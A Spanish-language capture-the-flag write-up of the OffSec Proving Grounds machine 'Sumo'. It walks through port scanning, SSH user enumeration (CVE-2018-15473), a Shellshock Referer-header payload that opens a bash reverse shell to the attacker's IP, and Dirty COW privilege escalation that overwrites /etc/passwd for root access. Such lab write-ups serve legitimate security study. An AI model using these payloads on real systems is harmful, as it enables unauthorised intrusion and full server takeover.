---
icon: linux
---

# Sumo

### Resumen

#### Detalles

| Campo                 | Detalle                |
| --------------------- | ---------------------- |
| **Nombre**            | Sumo                   |
| **Sistema Operativo** | Linux                  |
| **Plataforma**        | OffSec Proving Grounds |
| **Fecha**             | 16/11/2026             |
| **IP Objetivo**       | 192.168.131.87         |

#### Executive Summary

La máquina **Sumo** es un servidor web Linux con una instalación antigua de **Ubuntu 12.04**, y permitió comprometer el sistema completo encadenando dos vulnerabilidades públicas conocidas. El punto de entrada fue un script CGI en `/cgi-bin/test`, servido por **Apache 2.2.22** y afectado por **Shellshock**, que permitía ejecutar comandos del sistema a través de la cabecera `Referer`.

Con esa ejecución de comandos se obtuvo una reverse shell como `www-data`. La enumeración del sistema reveló un kernel 3.2.0-23-generic, afectado por **Dirty COW**.

Se compiló y ejecutó el exploit, que sobrescribe la entrada de `root` en `/etc/passwd` con una cuenta nueva con UID 0 y una contraseña elegida por el atacante. Con esas credenciales se accedió por SSH como la cuenta `toor` y se obtuvo **root**.

**Impacto:** compromiso total del servidor, incluyendo acceso como root, debido a un script CGI vulnerable a Shellshock y a un kernel sin actualizar afectado por Dirty COW.

#### Técnicas

* User Enumeration (CVE-2018-15473)
* Shellshock (CVE-2014-6271)
* Kernel Exploitation (Dirty COW, CVE-2016-5195)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering

```bash
> sudo nmap -sS -Pn -n -vv --min-rate 5000 -p- 192.168.131.87 -oG allPorts
```

Detección de servicios y versiones de los puertos descubiertos

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 5.9p1 Debian 5ubuntu1.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 06:cb:9e:a3:af:f0:10:48:c4:17:93:4a:2c:45:d9:48 (DSA)
|   2048 b7:c5:42:7b:ba:ae:9b:9b:71:90:e7:47:b4:a4:de:5a (RSA)
|_  256 fa:81:cd:00:2d:52:66:0b:70:fc:b8:40:fa:db:18:30 (ECDSA)
80/tcp open  http    Apache httpd 2.2.22 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.2.22 (Ubuntu)
| http-methods: 
|_  Supported Methods: OPTIONS GET HEAD POST
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

| Puerto | Servicio | Versión                                                       |
| ------ | -------- | ------------------------------------------------------------- |
| 22/tcp | ssh      | OpenSSH 5.9p1 Debian 5ubuntu1.10 (Ubuntu Linux; protocol 2.0) |
| 80/tcp | http     | Apache httpd 2.2.22 ((Ubuntu))                                |

Las versiones de ambos servicios son antiguas y sitúan la máquina en un Ubuntu de la rama 12.04.

#### Enumeration

##### Web

Fuzzing del directorio `/cgi-bin/`

```bash
> ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt -u http://192.168.131.87/cgi-bin/FUZZ

test              [Status: 200, Size: 14, Words: 3, Lines: 2, Duration: 45ms]
```

* El script `/cgi-bin/test` responde con un mensaje por defecto.

<figure><img src="../../../.gitbook/assets/Navegador mostrando la respuesta CGI Default del script test.png" alt="Navegador mostrando la respuesta CGI Default del script test"><figcaption><p>El script /cgi-bin/test responde con el mensaje CGI Default</p></figcaption></figure>

**Resultado:** Un script CGI ejecutándose sobre Apache 2.2.22 es un candidato directo a **Shellshock**.

##### SSH

Se comprobó si el servicio SSH permitía enumerar usuarios mediante CVE-2018-15473.

```bash
> python3 ssh_enum_suite.py 192.168.131.87 sumo
```

```
[*] Banner: SSH-2.0-OpenSSH_5.9p1 Debian-5ubuntu1.10
  [OK] malformed (CVE-2018-15473)
[+] Explotando con «malformed» (CVE-2018-15473)
[+] sumo — válido
```

<figure><img src="../../../.gitbook/assets/Salida del script de enumeracion SSH confirmando que el usuario sumo es valido.png" alt="Salida del script de enumeracion SSH confirmando que el usuario sumo es valido"><figcaption><p>El servidor confirma la existencia del usuario sumo mediante CVE-2018-15473</p></figcaption></figure>

**Usuarios comprobados**:

* `root`: válido
* `sumo`: válido
* `offsec`: inválido

**Resultado:** El host es vulnerable a enumeración de usuarios y se confirma la existencia del usuario `sumo`.

### Explotación

#### Foothold

* **Vulnerabilidad:** Shellshock (CVE-2014-6271) en el script CGI `/cgi-bin/test`
* **Exploit:** `curl`, Burp Suite
* **Procedimiento:**

1. **Se confirma la ejecución de comandos**: Se envía la definición de función de Bash seguida del comando en la cabecera `Referer`, que el script CGI pasa al entorno.

```bash
> curl -v http://192.168.131.87/cgi-bin/test -H "Referer: () { test;}; echo 'Content-Type: text/plain'; echo; echo; /usr/bin/id; exit"
```

<figure><img src="../../../.gitbook/assets/Peticion y respuesta en Burp mostrando la salida del comando id.png" alt="Peticion y respuesta en Burp mostrando la salida del comando id"><figcaption><p>La respuesta del servidor devuelve la salida de id como www-data</p></figcaption></figure>

Se obtuvo ejecución de comandos como el usuario: `www-data`

2. **Se obtiene una reverse shell**: Se deja un listener en la máquina atacante y se repite la petición cambiando el comando por una shell de Bash contra ese puerto.

```bash
# Máquina atacante
> rlwrap -Acr netcat -lvnp 9401
```

```http
GET /cgi-bin/test HTTP/1.1
Host: 192.168.131.87
Referer: () { test;}; echo 'Content-Type: text/plain'; echo; echo; /bin/bash -i >& /dev/tcp/192.168.45.201/9401 0>&1; exit
```

<figure><img src="../../../.gitbook/assets/Peticion en Burp con el payload de reverse shell en la cabecera Referer.png" alt="Peticion en Burp con el payload de reverse shell en la cabecera Referer"><figcaption><p>El payload de la cabecera Referer lanza una shell contra la maquina atacante</p></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Listener de netcat recibiendo la conexion y salida del comando id (1).png" alt="Listener de netcat recibiendo la conexion y salida del comando id"><figcaption><p>La reverse shell se recibe como el usuario www-data</p></figcaption></figure>

Se obtuvo una shell como: `www-data`

* **Evidencia:** (`local.txt`)

<figure><img src="../../../.gitbook/assets/Contenido del archivo local.txt leido como www-data.png" alt="Contenido del archivo local.txt leido como www-data"><figcaption><p>Lectura de la flag local.txt desde la cuenta de www-data</p></figcaption></figure>

#### Privesc

* **Vulnerabilidad:** Kernel Exploitation (Dirty COW, CVE-2016-5195)
* **Exploit:** <a href="https://raw.githubusercontent.com/FireFart/dirtycow/master/dirty.c" target="_blank">https://raw.githubusercontent.com/FireFart/dirtycow/master/dirty.c</a>
* **Procedimiento:**

1. **Se identifica la versión del kernel**: El kernel es anterior a los parches de Dirty COW, por lo que la máquina es vulnerable.

```bash
> uname -a
Linux ubuntu 3.2.0-23-generic #36-Ubuntu SMP Tue Apr 10 20:39:51 UTC 2012 x86_64 x86_64 x86_64 GNU/Linux
```

2. **Se transfiere y compila el exploit**: Se descarga `dirty.c` desde la máquina atacante y se compila en la víctima.

```bash
# Máquina víctima
> wget http://192.168.45.201:9400/dirty.c
> gcc -pthread dirty.c -o dirty -lcrypt
> chmod +x dirty
```

3. **Se ejecuta el exploit**: Esta variante de Dirty COW sobrescribe la entrada de `root` en `/etc/passwd` con una cuenta nueva con UID 0, y pide la contraseña que se le asignará.

```bash
> ./dirty
New Password: pepe123
```

4. **Se accede por SSH con la cuenta creada**: La cuenta resultante es `toor`, con UID 0.

```bash
> ssh toor@192.168.131.87
```

<figure><img src="../../../.gitbook/assets/Sesion SSH como toor mostrando uid 0 en la salida de id.png" alt="Sesion SSH como toor mostrando uid 0 en la salida de id"><figcaption><p>Acceso por SSH con la cuenta toor creada por el exploit, con UID 0</p></figcaption></figure>

Se obtuvo acceso como: `toor` (UID 0)

* **Evidencia:** (`proof.txt`)

<figure><img src="../../../.gitbook/assets/Contenido del archivo proof.txt leido como toor.png" alt="Contenido del archivo proof.txt leido como toor"><figcaption><p>Lectura de la flag proof.txt desde la cuenta con UID 0</p></figcaption></figure>

#### Notes

* La IP objetivo durante la resolución fue `192.168.131.87` y la IP de la VPN del atacante `192.168.45.201`. Ambas cambian al reiniciar la máquina, así que hay que actualizar la del payload de la reverse shell.
* El `dirty.c` se sirve desde un servidor HTTP levantado en la máquina atacante en el puerto `9400`.
* Dirty COW reescribe `/etc/passwd`, así que conviene restaurar el archivo original (el exploit guarda una copia) antes de dejar la máquina, ya que la cuenta `root` deja de existir mientras dura el cambio.
